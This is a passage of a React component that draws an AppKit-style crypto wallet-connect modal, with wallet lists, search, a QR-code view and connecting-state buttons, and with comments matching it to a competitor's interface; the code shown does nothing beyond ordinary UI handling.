                  <path d="M10 3L5 8L10 13" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round"/>
                </svg>
              </button>
            ) : (
              <button 
                onClick={() => setView('whatIsWallet')}
                className="flex items-center justify-center transition-colors"
                style={{ 
                  padding: APPKIT.spacing['2xs'],
                  borderRadius: APPKIT.borderRadius.xxs,
                  backgroundColor: 'transparent',
                  color: APPKIT.colors.fg100,
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass002}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = 'transparent'}
              >
                {/* helpCircle icon - from @reown/appkit-ui source */}
                <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
                  <path
                    fill="currentColor"
                    d="M8.51 5.66a.83.83 0 0 0-.57-.2.83.83 0 0 0-.52.28.8.8 0 0 0-.25.52 1 1 0 0 1-2 0c0-.75.34-1.43.81-1.91a2.75 2.75 0 0 1 4.78 1.92c0 1.24-.8 1.86-1.25 2.2l-.04.03c-.47.36-.5.43-.5.65a1 1 0 1 1-2 0c0-1.25.8-1.86 1.24-2.2l.04-.04c.47-.36.5-.43.5-.65 0-.3-.1-.49-.24-.6ZM9.12 11.87a1.13 1.13 0 1 1-2.25 0 1.13 1.13 0 0 1 2.25 0Z"
                  />
                  <path
                    fill="currentColor"
                    fillRule="evenodd"
                    d="M0 8a8 8 0 1 1 16 0A8 8 0 0 1 0 8Zm8-6a6 6 0 1 0 0 12A6 6 0 0 0 8 2Z"
                    clipRule="evenodd"
                  />
                </svg>
              </button>
            )}
            
            {/* Title - centered (text-transform: capitalize) */}
            <h2 
              className="absolute left-1/2 -translate-x-1/2"
              style={{ 
                color: APPKIT.colors.fg100,
                fontSize: APPKIT.typography.paragraph,
                fontWeight: APPKIT.font.weight.bold,
                lineHeight: '1.2',
                letterSpacing: APPKIT.letterSpacing.paragraph,
                textTransform: view === 'whatIsWallet' ? 'none' : 'capitalize',
              }}
            >
              {view === 'whatIsWallet' ? 'What Is A Wallet?' :
               view === 'all' ? 'All Wallets' : 
               (view === 'qrcode' || view === 'connecting' || view === 'error') && selectedWallet ? selectedWallet.name : 
               'Connect Wallet'}
            </h2>
            
            {/* Close button - wui-icon-link */}
            <button 
                onClick={onClose}
                className="flex items-center justify-center transition-colors"
                style={{ 
                  padding: APPKIT.spacing['2xs'],
                  borderRadius: APPKIT.borderRadius.xxs,
                  backgroundColor: 'transparent',
                  color: APPKIT.colors.fg100,
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass002}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = 'transparent'}
              >
                <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
                  <path d="M3.5 3.5L12.5 12.5M3.5 12.5L12.5 3.5" stroke="currentColor" strokeWidth="1.2" strokeLinecap="round"/>
                </svg>
              </button>
          </div>

          {/* Content - padding varies per view */}
          <div>
            {/* Main View - connect-methods: padding 3xs s s s, gap s */}
            {view === 'main' && (
              <>
              <div style={{ 
                display: 'flex', 
                flexDirection: 'column', 
                rowGap: APPKIT.spacing.xs,
                padding: `${APPKIT.spacing['3xs']} ${APPKIT.spacing.s} ${APPKIT.spacing.s} ${APPKIT.spacing.s}`,
                maxHeight: '425px',
                overflowY: 'scroll',
                overflowX: 'hidden',
                scrollbarWidth: 'none',
              }}
              className="hide-scrollbar"
              >
                {/* Unified wallet list: installed first, then non-installed featured, capped at max(installed, 5) */}
                {visibleWallets.map((wallet) => (
                      <button
                        key={wallet.id}
                        onClick={() => handleWalletClick(wallet)}
                        className="w-full flex items-center transition-colors"
                        style={{
                          columnGap: APPKIT.spacing.s,
                          padding: `${APPKIT.spacing['2xs']} ${APPKIT.spacing.l} ${APPKIT.spacing['2xs']} ${APPKIT.spacing.xs}`,
                          borderRadius: APPKIT.borderRadius.xs,
                          backgroundColor: APPKIT.colors.grayGlass002,
                          color: APPKIT.colors.fg100,
                        }}
                        onMouseEnter={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass005}
                        onMouseLeave={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass002}
                      >
                        <div 
                          className="flex-shrink-0 overflow-hidden flex items-center justify-center relative"
                          style={{
                            width: APPKIT.walletImageSize.sm,
                            height: APPKIT.walletImageSize.sm,
                            borderRadius: APPKIT.borderRadius.xxs,
                            backgroundColor: APPKIT.colors.grayGlass002,
                          }}
                        >
                          <img 
                            src={wallet.icon} 
                            alt={wallet.name}
                            style={{ width: '100%', height: '100%', objectFit: 'cover', borderRadius: 'inherit' }}
                            onError={(e) => {
                              e.target.onerror = null;
                              e.target.src = `https://ui-avatars.com/api/?name=${wallet.name.charAt(0)}&background=363636&color=fff&size=40`;
                            }}
                          />
                          <div style={{
                            position: 'absolute',
                            inset: 0,
                            borderRadius: 'inherit',
                            border: `1px solid ${APPKIT.colors.grayGlass010}`,
                            pointerEvents: 'none',
                          }} />
                        </div>
                        <span 
                          className="flex-1 text-left"
                          style={{
                            fontSize: APPKIT.typography.paragraph,
                            lineHeight: '1.2',
                            letterSpacing: APPKIT.letterSpacing.paragraph,
                            fontWeight: APPKIT.font.weight.regular,
                            color: 'inherit',
                          }}
                        >
                          {wallet.name}
                        </span>
                        {/* Tag: INSTALLED (success) or POPULAR (accent) */}
                        {wallet._tag === 'installed' && (
                          <span style={{
                            display: 'flex', justifyContent: 'center', alignItems: 'center',
                            height: APPKIT.spacing.m, padding: `0 ${APPKIT.spacing['3xs']}`,
                            borderRadius: APPKIT.borderRadius['5xs'],
                            backgroundColor: APPKIT.colors.iconBoxBgSuccess, color: APPKIT.colors.success100,
                            fontSize: APPKIT.typography.micro, fontWeight: APPKIT.font.weight.medium,
                            textTransform: 'uppercase', letterSpacing: APPKIT.letterSpacing.mini, lineHeight: '1.2',
                          }}>Installed</span>
                        )}
                        {wallet._tag === 'popular' && (
                          <span style={{
                            display: 'flex', justifyContent: 'center', alignItems: 'center',
                            height: APPKIT.spacing.m, padding: `0 ${APPKIT.spacing['3xs']}`,
                            borderRadius: APPKIT.borderRadius['5xs'],
                            backgroundColor: APPKIT.colors.accentGlass015, color: APPKIT.colors.accent100,
                            fontSize: APPKIT.typography.micro, fontWeight: APPKIT.font.weight.medium,
                            textTransform: 'uppercase', letterSpacing: APPKIT.letterSpacing.mini, lineHeight: '1.2',
                          }}>POPULAR</span>
                        )}
                      </button>
                    ))}

                {/* All Wallets Button */}
                <button
                  onClick={() => setView('all')}
                  className="w-full flex items-center transition-colors"
                  style={{
                    columnGap: APPKIT.spacing.s,
                    padding: `${APPKIT.spacing['2xs']} ${APPKIT.spacing.l} ${APPKIT.spacing['2xs']} ${APPKIT.spacing.xs}`,
                    borderRadius: APPKIT.borderRadius.xs,
                    backgroundColor: APPKIT.colors.grayGlass002,
                    color: APPKIT.colors.fg100,
                  }}
                  onMouseEnter={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass005}
                  onMouseLeave={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass002}
                >
                  {/* wui-all-wallets-image - 2x2 grid of wallet icons */}
                  <div 
                    className="flex items-center justify-center flex-shrink-0 flex-wrap relative"
                    style={{
                      width: APPKIT.walletImageSize.sm,
                      height: APPKIT.walletImageSize.sm,
                      borderRadius: APPKIT.borderRadius.xxs,
                      backgroundColor: APPKIT.colors.grayGlass002,
                      gap: APPKIT.spacing['4xs'],
                      padding: '3.75px',
                    }}
                  >
                    {/* 4 mini wallet icons - 14x14 each */}
                    {FEATURED_WALLETS.slice(0, 4).map((wallet, idx) => (
                      <div 
                        key={idx}
                        className="overflow-hidden"
                        style={{
                          width: '14px',
                          height: '14px',
                          borderRadius: APPKIT.borderRadius['5xs'],
                          backgroundColor: APPKIT.colors.grayGlass010,
                        }}
                      >
                        <img 
                          src={wallet.icon} 
                          alt=""
                          style={{ width: '100%', height: '100%', objectFit: 'cover' }}
                        />
                      </div>
                    ))}
                    {/* Border overlay */}
                    <div style={{
                      position: 'absolute',
                      inset: 0,
                      borderRadius: 'inherit',
                      border: `1px solid ${APPKIT.colors.grayGlass010}`,
                      pointerEvents: 'none',
                    }} />
                  </div>
                  <span 
                    className="flex-1 text-left"
                    style={{
                      fontSize: APPKIT.typography.paragraph,
                      lineHeight: '1.2',
                      letterSpacing: APPKIT.letterSpacing.paragraph,
                      fontWeight: APPKIT.font.weight.regular,
                      color: 'inherit',
                    }}
                  >
                    All Wallets
                  </span>
                  {/* Count tag (shade variant) */}
                  <span 
                    style={{
                      padding: '2px 5px',
                      borderRadius: APPKIT.borderRadius['5xs'],
                      backgroundColor: APPKIT.colors.grayGlass010,
                      color: APPKIT.colors.fg200,
                      fontFamily: 'inherit',
                      fontSize: APPKIT.typography.micro,
                      lineHeight: '10px',
                      fontWeight: '600',
                      letterSpacing: APPKIT.letterSpacing.micro,
                      display: 'inline-block',
                      flexShrink: 0,
                    }}
                  >
                    120+
                  </span>
                </button>
              </div>
              {/* Get Started Link - OUTSIDE scrollable area (matches competitor's w3m-wallet-guide) */}
              <div className="text-center" style={{ padding: `${APPKIT.spacing.s} ${APPKIT.spacing.l} ${APPKIT.spacing.xxl} ${APPKIT.spacing.l}` }}>
                <span style={{ fontSize: APPKIT.typography.small, color: APPKIT.colors.fg200 }}>
                  Haven't got a wallet?{' '}
                  <a 
                    href="https://phantom.app/" 
                    target="_blank" 
                    rel="noopener" 
                    style={{ color: APPKIT.colors.accent100 }}
                    className="hover:underline"
                  >
                    Get started
                  </a>
                </span>
              </div>
              </>
            )}

            {/* All Wallets View - own padding per section */}
            {view === 'all' && (
              <div>
                {/* Search - wui-input-text style - always visible */}
                <div 
                  className="relative"
                  style={{ 
                    padding: `0 ${APPKIT.spacing.s} ${APPKIT.spacing.s}`,
                  }}
                >
                  {/* Search icon - wui-icon[data-input='sm'] left: 12px */}
                  <svg 
                    className="absolute pointer-events-none" 
                    style={{
                      left: `calc(${APPKIT.spacing.s} + 10px)`,
                      top: `calc(50% - ${APPKIT.spacing.s} / 2)`,
                      transform: 'translateY(-50%)',
                      color: APPKIT.colors.fg275,
                    }}
                    width="16" 
                    height="16" 
                    viewBox="0 0 20 20" 
                    fill="none"
                  >
                    <circle cx="9" cy="9" r="6" stroke="currentColor" strokeWidth="1.5"/>
                    <path d="M14 14L17 17" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round"/>
                  </svg>
                  <input
                    type="text"
                    placeholder="Search wallet"
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    className="w-full transition-all focus:outline-none"
                    style={{
                      color: APPKIT.colors.fg100,
                      fontSize: APPKIT.typography.paragraph,
                      lineHeight: '1.4',
                      letterSpacing: APPKIT.letterSpacing.paragraph,
                      fontWeight: APPKIT.font.weight.light,
                      backgroundColor: APPKIT.colors.grayGlass002,
                      border: 'none',
                      boxShadow: `inset 0 0 0 1px ${APPKIT.colors.grayGlass002}`,
                      borderRadius: APPKIT.borderRadius.xs,
                      padding: `9px ${APPKIT.spacing.m} 10px 36px`,
                      caretColor: APPKIT.colors.accent100,
                      fontFamily: 'inherit',
                    }}
                    onFocus={(e) => {
                      e.target.style.backgroundColor = APPKIT.colors.grayGlass005;
                      e.target.style.boxShadow = `inset 0 0 0 1px ${APPKIT.colors.accent100}, 0px 0px 0px 4px ${APPKIT.colors.accentGlass020}`;
                    }}
                    onBlur={(e) => {
                      e.target.style.backgroundColor = APPKIT.colors.grayGlass002;
                      e.target.style.boxShadow = `inset 0 0 0 1px ${APPKIT.colors.grayGlass002}`;
                    }}
                  />
                </div>

                {/* Wallet Grid - w3m-all-wallets-list: wui-grid with padding xs s s s */}
                <div 
                  style={{ 
                    maxHeight: 'clamp(360px, 400px, 80vh)',
                    overflowY: 'scroll',
                    overflowX: 'hidden',
                    scrollbarWidth: 'none',
                    display: 'grid',
                    gridTemplateColumns: 'repeat(auto-fill, 104px)',
                    gridAutoRows: 'min-content',
                    justifyContent: 'space-between',
                    padding: `${APPKIT.spacing.xs} ${APPKIT.spacing.s} ${APPKIT.spacing.s} ${APPKIT.spacing.s}`,
                  }}
                  className="hide-scrollbar"
                >
                    {filteredWallets.map((wallet) => (
                      <button
                        key={wallet.id}
                        onClick={() => handleWalletClick(wallet)}
                        className="flex flex-col items-center justify-center transition-all"
                        style={{
                          width: '104px',
                          rowGap: APPKIT.spacing.xs,
                          padding: `${APPKIT.spacing.s} 0`,
                          backgroundColor: APPKIT.colors.grayGlass002,
                          borderRadius: `clamp(0px, ${APPKIT.borderRadius.xs}, 20px)`,
                          border: 'none',
                          outline: 'none',
                          cursor: 'pointer',
                          position: 'relative',
                          transition: `background-color ${APPKIT.durations.lg} ${APPKIT.easings.easeOutPower1}, border-radius ${APPKIT.durations.lg} ${APPKIT.easings.easeOutPower1}`,
                        }}
                        onMouseEnter={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass005}
                        onMouseLeave={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass002}
                      >
                        {/* Wallet icon - 56x56 (md size), 16px radius */}
                        <div 
                          className="overflow-hidden flex items-center justify-center relative"
                          style={{
                            width: APPKIT.walletImageSize.md,
                            height: APPKIT.walletImageSize.md,
                            borderRadius: APPKIT.borderRadius.xs,
                            backgroundColor: APPKIT.colors.grayGlass002,
                          }}
                        >
                          <img 
                            src={wallet.icon} 
                            alt={wallet.name}
                            style={{ width: '100%', height: '100%', objectFit: 'cover' }}
                            onError={(e) => {
                              e.target.onerror = null;
                              e.target.src = `https://ui-avatars.com/api/?name=${wallet.name.charAt(0)}&background=363636&color=fff&size=56`;
                            }}
                          />
                          {/* Border overlay */}
                          <div style={{
                            position: 'absolute',
                            inset: 0,
                            borderRadius: 'inherit',
                            border: `1px solid ${APPKIT.colors.grayGlass010}`,
                            pointerEvents: 'none',
                          }} />
                        </div>
                        {/* Wallet name - tiny-500 (12px), truncated, max-width 86px */}
                        <span 
                          className="text-center"
                          style={{
                            fontSize: APPKIT.typography.tiny,
                            fontWeight: APPKIT.font.weight.regular,
                            lineHeight: '1.2',
                            letterSpacing: APPKIT.letterSpacing.tiny,
                            color: APPKIT.colors.fg100,
                            maxWidth: '86px',
                            overflow: 'hidden',
                            textOverflow: 'ellipsis',
                            whiteSpace: 'nowrap',
                          }}
                        >
                          {wallet.name}
                        </span>
                      </button>
                    ))}
                </div>
              </div>
            )}

            {/* QR Code View - exact match of w3m-connecting-wc-qrcode */}
            {view === 'qrcode' && selectedWallet && (
              <div 
                style={{ 
                  display: 'flex', 
                  flexDirection: 'column', 
                  alignItems: 'center',
                  padding: `0 ${APPKIT.spacing.xl} ${APPKIT.spacing.xl} ${APPKIT.spacing.xl}`,
                  gap: APPKIT.spacing.xl,
                }}
              >
                {/* QR Code - wui-shimmer wrapper with wui-qr-code inside */}
                <div 
                  style={{
                    width: '100%',
                    aspectRatio: '1 / 1',
                    borderRadius: `clamp(0px, ${APPKIT.borderRadius.l}, 40px)`,
                    overflow: 'hidden',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                  }}
                >
                  <AppKitQrCode
                    uri={qrCodeUrl}
                    size={320}
                    theme="dark"
                    imageSrc={selectedWallet.icon}
                  />
                </div>

                {/* Instruction text - paragraph-500 fg-100 */}
                <span
                  style={{
                    color: APPKIT.colors.fg100,
                    fontSize: APPKIT.typography.paragraph,
                    fontWeight: APPKIT.font.weight.medium,
                    lineHeight: '1.2',
                    letterSpacing: APPKIT.letterSpacing.paragraph,
                    textAlign: 'center',
                  }}
                >
                  Scan this QR Code with your phone
                </span>

                {/* Copy link - wui-link style */}
                <button
                  onClick={copyQrUrl}
                  style={{
                    display: 'inline-flex',
                    alignItems: 'center',
                    gap: APPKIT.spacing.xxs,
                    background: 'none',
                    border: 'none',
                    cursor: 'pointer',
                    padding: `${APPKIT.spacing['3xs']} ${APPKIT.spacing.xxs}`,
                    borderRadius: APPKIT.borderRadius.xs,
                    color: APPKIT.colors.fg200,
                    fontSize: APPKIT.typography.small,
                    fontWeight: APPKIT.font.weight.medium,
                    lineHeight: '1.2',
                    letterSpacing: APPKIT.letterSpacing.small,
                    transition: `color 200ms ease, background-color 200ms ease`,
                  }}
                  onMouseEnter={(e) => {
                    e.currentTarget.style.color = APPKIT.colors.fg300;
                    e.currentTarget.style.backgroundColor = APPKIT.colors.grayGlass005;
                  }}
                  onMouseLeave={(e) => {
                    e.currentTarget.style.color = APPKIT.colors.fg200;
                    e.currentTarget.style.backgroundColor = 'transparent';
                  }}
                >
                  {/* Copy icon from AppKit source */}
                  <svg width="12" height="12" viewBox="0 0 16 16" fill="none">
                    <path
                      fill="currentColor"
                      fillRule="evenodd"
                      clipRule="evenodd"
                      d="M9.21498 1.28565H10.5944C11.1458 1.28562 11.6246 1.2856 12.0182 1.32093C12.4353 1.35836 12.853 1.44155 13.2486 1.66724C13.7005 1.92498 14.0749 2.29935 14.3326 2.75122C14.5583 3.14689 14.6415 3.56456 14.6789 3.9817C14.7143 4.37531 14.7142 4.85403 14.7142 5.40545V6.78489C14.7142 7.33631 14.7143 7.81503 14.6789 8.20865C14.6415 8.62578 14.5583 9.04345 14.3326 9.43912C14.0749 9.89099 13.7005 10.2654 13.2486 10.5231C12.853 10.7488 12.4353 10.832 12.0182 10.8694C11.7003 10.8979 11.3269 10.9034 10.9045 10.9045C10.9034 11.3269 10.8979 11.7003 10.8694 12.0182C10.832 12.4353 10.7488 12.853 10.5231 13.2486C10.2654 13.7005 9.89099 14.0749 9.43912 14.3326C9.04345 14.5583 8.62578 14.6415 8.20865 14.6789C7.81503 14.7143 7.33631 14.7142 6.78489 14.7142H5.40545C4.85403 14.7142 4.37531 14.7143 3.9817 14.6789C3.56456 14.6415 3.14689 14.5583 2.75122 14.3326C2.29935 14.0749 1.92498 13.7005 1.66724 13.2486C1.44155 12.853 1.35836 12.4353 1.32093 12.0182C1.2856 11.6246 1.28562 11.1458 1.28565 10.5944V9.21498C1.28562 8.66356 1.2856 8.18484 1.32093 7.79122C1.35836 7.37409 1.44155 6.95642 1.66724 6.56074C1.92498 6.10887 2.29935 5.73451 2.75122 5.47677C3.14689 5.25108 3.56456 5.16789 3.9817 5.13045C4.2996 5.10192 4.67301 5.09645 5.09541 5.09541C5.09645 4.67302 5.10192 4.2996 5.13045 3.9817C5.16789 3.56456 5.25108 3.14689 5.47676 2.75122C5.73451 2.29935 6.10887 1.92498 6.56074 1.66724C6.95642 1.44155 7.37409 1.35836 7.79122 1.32093C8.18484 1.2856 8.66356 1.28562 9.21498 1.28565ZM5.09541 7.09552C4.68397 7.09667 4.39263 7.10161 4.16046 7.12245C3.88053 7.14757 3.78516 7.18949 3.74214 7.21403C3.60139 7.29431 3.48478 7.41091 3.4045 7.55166C3.37997 7.59468 3.33804 7.69005 3.31292 7.96999C3.28659 8.26345 3.28565 8.65147 3.28565 9.25708V10.5523C3.28565 11.1579 3.28659 11.5459 3.31292 11.8394C3.33804 12.1193 3.37997 12.2147 3.4045 12.2577C3.48478 12.3985 3.60139 12.5151 3.74214 12.5954C3.78516 12.6199 3.88053 12.6618 4.16046 12.6869C4.45393 12.7133 4.84195 12.7142 5.44755 12.7142H6.74279C7.3484 12.7142 7.73641 12.7133 8.02988 12.6869C8.30981 12.6618 8.40518 12.6199 8.44821 12.5954C8.58895 12.5151 8.70556 12.3985 8.78584 12.2577C8.81038 12.2147 8.8523 12.1193 8.87742 11.8394C8.89825 11.6072 8.90319 11.3159 8.90435 10.9045C8.48219 10.9034 8.10898 10.8979 7.79122 10.8694C7.37409 10.832 6.95641 10.7488 6.56074 10.5231C6.10887 10.2654 5.73451 9.89099 5.47676 9.43912C5.25108 9.04345 5.16789 8.62578 5.13045 8.20865C5.10194 7.89089 5.09645 7.51767 5.09541 7.09552ZM7.96999 3.31292C7.69005 3.33804 7.59468 3.37997 7.55166 3.4045C7.41091 3.48478 7.29431 3.60139 7.21403 3.74214C7.18949 3.78516 7.14757 3.88053 7.12245 4.16046C7.09611 4.45393 7.09517 4.84195 7.09517 5.44755V6.74279C7.09517 7.3484 7.09611 7.73641 7.12245 8.02988C7.14757 8.30981 7.18949 8.40518 7.21403 8.4482C7.29431 8.58895 7.41091 8.70556 7.55166 8.78584C7.59468 8.81038 7.69005 8.8523 7.96999 8.87742C8.26345 8.90376 8.65147 8.9047 9.25708 8.9047H10.5523C11.1579 8.9047 11.5459 8.90376 11.8394 8.87742C12.1193 8.8523 12.2147 8.81038 12.2577 8.78584C12.3985 8.70556 12.5151 8.58895 12.5954 8.4482C12.6199 8.40518 12.6618 8.30981 12.6869 8.02988C12.7133 7.73641 12.7142 7.3484 12.7142 6.74279V5.44755C12.7142 4.84195 12.7133 4.45393 12.6869 4.16046C12.6618 3.88053 12.6199 3.78516 12.5954 3.74214C12.5151 3.60139 12.3985 3.48478 12.2577 3.4045C12.2147 3.37997 12.1193 3.33804 11.8394 3.31292C11.5459 3.28659 11.1579 3.28565 10.5523 3.28565H9.25708C8.65147 3.28565 8.26345 3.28659 7.96999 3.31292Z"
                    />
                  </svg>
                  <span>{statusText === 'Link copied!' ? 'Copied!' : 'Copy link'}</span>
                </button>
              </div>
            )}

            {/* Connecting View - exact match of w3m-connecting-widget */}
            {view === 'connecting' && selectedWallet && (() => {
              const mobile = isMobile();
              const installed = isWalletInstalled(selectedWallet.id);
              // Competitor offset 511080: branching logic for w3m-connecting-view
              // Competitor offset 212525: wallet.ge ? push('Connecting') : push('ConnectingQr')
              // ge/external wallets go to Connecting view; non-ge go to ConnectingQr (QR code)
              const hasGe = selectedWallet.ge === true;
              const isExternal = selectedWallet.icon && !selectedWallet.icon.startsWith('data:');
              const geOrExternal = hasGe || isExternal;
              let headerText, subtitleText, buttons;

              if (!installed) {
                if (geOrExternal && !mobile) {
                  // Branch: ge/external + not installed + desktop
                  // Competitor offset 511080 else branch (desktop): empty buttons, mobile browser text
                  headerText = `Continue in ${selectedWallet.name}`;
                  subtitleText = `Please open this page in the ${selectedWallet.name} in\u2011app Web3 browser on your mobile.`;
                  buttons = null;
                } else if (geOrExternal && mobile) {
                  // Branch: ge/external + not installed + mobile
                  // Competitor: "Please open this page in {name} in-app Web3 browser." + Copy URL + Open Wallet
                  headerText = `Continue in ${selectedWallet.name}`;
                  subtitleText = `Please open this page in the ${selectedWallet.name} in\u2011app Web3 browser.`;
                  buttons = (
                    <div style={{ display: 'flex', gap: APPKIT.spacing['1xs'], margin: `${APPKIT.spacing.xxs} 0 0 0` }}>
                      <button
                        onClick={async () => {
                          try {
                            await navigator.clipboard.writeText(qrCodeUrl || window.location.href);
                            setStatusText('Link copied!');
                            setTimeout(() => setStatusText(''), 2000);
                          } catch { setStatusText('Failed to copy'); }
                        }}
                        style={{
                          display: 'flex', alignItems: 'center', justifyContent: 'center',
                          gap: 6, padding: '9px 16px', borderRadius: 28,
                          height: 36,
                          border: 'none', cursor: 'pointer',
                          backgroundColor: '#fff', color: '#141414',
                          boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                          fontSize: 14, fontWeight: 600,
                          letterSpacing: '-0.56px', lineHeight: '16px',
                          fontFamily: 'inherit', whiteSpace: 'nowrap',
                        }}
                        onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                        onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                      >
                        <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
                          <rect x="5" y="1" width="10" height="10" rx="2" stroke="currentColor" strokeWidth="1.2" />
                          <path d="M3 5H2a1 1 0 0 0-1 1v8a1 1 0 0 0 1 1h8a1 1 0 0 0 1-1v-1" stroke="currentColor" strokeWidth="1.2" />
                        </svg>
                        Copy URL
                      </button>
                      <button
                        onClick={() => {
                          const dl = WALLET_DEEP_LINKS[selectedWallet.id];
                          if (dl && qrCodeUrl) navigateToDeepLink(selectedWallet.id, dl(qrCodeUrl), qrCodeUrl);
                        }}
                        style={{
                          display: 'flex', alignItems: 'center', justifyContent: 'center',
                          gap: 6, padding: '9px 16px', borderRadius: 28,
                          height: 36,
                          border: 'none', cursor: 'pointer',
                          backgroundColor: APPKIT.colors.accent100, color: '#fff',
                          boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                          fontSize: 14, fontWeight: 600,
                          letterSpacing: '-0.56px', lineHeight: '16px',
                          fontFamily: 'inherit', whiteSpace: 'nowrap',
                        }}
                        onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                        onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                      >
                        <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
                          <path d="M12 4H4M12 4v8M12 4 4 12" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round" />
                        </svg>
                        Open Wallet
                      </button>
                    </div>
                  );
                } else {
                // Not installed (no ge) — shows briefly before QR code view replaces it
                headerText = `Continue in ${selectedWallet.name}`;
                subtitleText = mobile
                  ? 'Open and continue in the wallet app'
                  : 'Accept connection request in the wallet';
                buttons = (
                  <div style={{ display: 'flex', gap: APPKIT.spacing['1xs'], margin: `${APPKIT.spacing.xxs} 0 0 0` }}>
                    <button
                      onClick={() => { if (selectedWallet) handleWalletClick(selectedWallet); }}
                      style={{
                        display: 'flex', alignItems: 'center', justifyContent: 'center',
                        gap: 6, padding: '9px 16px', borderRadius: 28,
                        height: 36,
                        border: 'none', cursor: 'pointer',
                        backgroundColor: APPKIT.colors.accent100, color: '#fff',
                        boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                        fontSize: 14, fontWeight: 600,
                        letterSpacing: '-0.56px', lineHeight: '16px',
                        fontFamily: 'inherit', whiteSpace: 'nowrap',
                      }}
                      onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                      onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                    >
                      {/* Exact competitor wui-icon name="refresh" */}
                      <svg width="14" height="14" viewBox="0 0 14 16" fill="none">
                        <path fill="currentColor" fillRule="evenodd" d="M3.94 1.04a1 1 0 0 1 .7 1.23l-.48 1.68a5.85 5.85 0 0 1 8.53 4.32 5.86 5.86 0 0 1-11.4 2.56 1 1 0 0 1 1.9-.57 3.86 3.86 0 1 0 1.83-4.5l1.87.53a1 1 0 0 1-.55 1.92l-4.1-1.15a1 1 0 0 1-.69-1.23l1.16-4.1a1 1 0 0 1 1.23-.7Z" clipRule="evenodd" />
                      </svg>
                      Try again
                    </button>
                    {mobile ? (
                      <button
                        onClick={() => {
                          openWalletDownload(selectedWallet.id);
                        }}
                        style={{
                          display: 'flex', alignItems: 'center', justifyContent: 'center',
                          gap: 6, padding: '9px 16px', borderRadius: 28,
                          height: 36,
                          border: 'none', cursor: 'pointer',
                          backgroundColor: '#fff', color: '#141414',
                          boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                          fontSize: 14, fontWeight: 600,
                          letterSpacing: '-0.56px', lineHeight: '16px',
                          fontFamily: 'inherit', whiteSpace: 'nowrap',
                        }}
                        onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                        onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                      >
                        {/* Exact competitor wui-icon name="download" */}
                        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                          <path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4M7 10l5 5 5-5M12 15V3" />
                        </svg>
                        Download
                      </button>
                    ) : (
                      <button
                        onClick={() => setView('qrcode')}
                        style={{
                          display: 'flex', alignItems: 'center', justifyContent: 'center',
                          gap: 6, padding: '9px 16px', borderRadius: 28,
                          height: 36,
                          border: 'none', cursor: 'pointer',
                          backgroundColor: '#fff', color: '#141414',
                          boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                          fontSize: 14, fontWeight: 600,
                          letterSpacing: '-0.56px', lineHeight: '16px',
                          fontFamily: 'inherit', whiteSpace: 'nowrap',
                        }}
                        onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                        onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                      >
                        <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
                          <rect x="1" y="1" width="5" height="5" rx="1" stroke="currentColor" strokeWidth="1.2" />
                          <rect x="10" y="1" width="5" height="5" rx="1" stroke="currentColor" strokeWidth="1.2" />
                          <rect x="1" y="10" width="5" height="5" rx="1" stroke="currentColor" strokeWidth="1.2" />
                          <rect x="10" y="10" width="2" height="2" fill="currentColor" />
                          <rect x="13" y="10" width="2" height="2" fill="currentColor" />
                          <rect x="10" y="13" width="2" height="2" fill="currentColor" />
                          <rect x="13" y="13" width="2" height="2" fill="currentColor" />
                        </svg>
                        Show QR
                      </button>
                    )}
                  </div>
                );
                }
              } else if (mobile) {
                // Installed + mobile: "Please open this page in {wallet} in‑app Web3 browser"
                headerText = `Continue in ${selectedWallet.name}`;
                subtitleText = `Please open this page in the ${selectedWallet.name} in\u2011app Web3 browser on your mobile.`;
                buttons = (
                  <div style={{ display: 'flex', gap: APPKIT.spacing['1xs'], margin: `${APPKIT.spacing.xxs} 0 0 0` }}>
                    <button
                      onClick={async () => {
                        try {
                          await navigator.clipboard.writeText(qrCodeUrl || window.location.href);
                          setStatusText('Link copied!');
                          setTimeout(() => setStatusText(''), 2000);
                        } catch { setStatusText('Failed to copy'); }
                      }}
                      style={{
                        display: 'flex', alignItems: 'center', justifyContent: 'center',
                        gap: 6, padding: '9px 16px', borderRadius: 28,
                        height: 36,
                        border: 'none', cursor: 'pointer',
                        backgroundColor: '#fff', color: '#141414',
                        boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
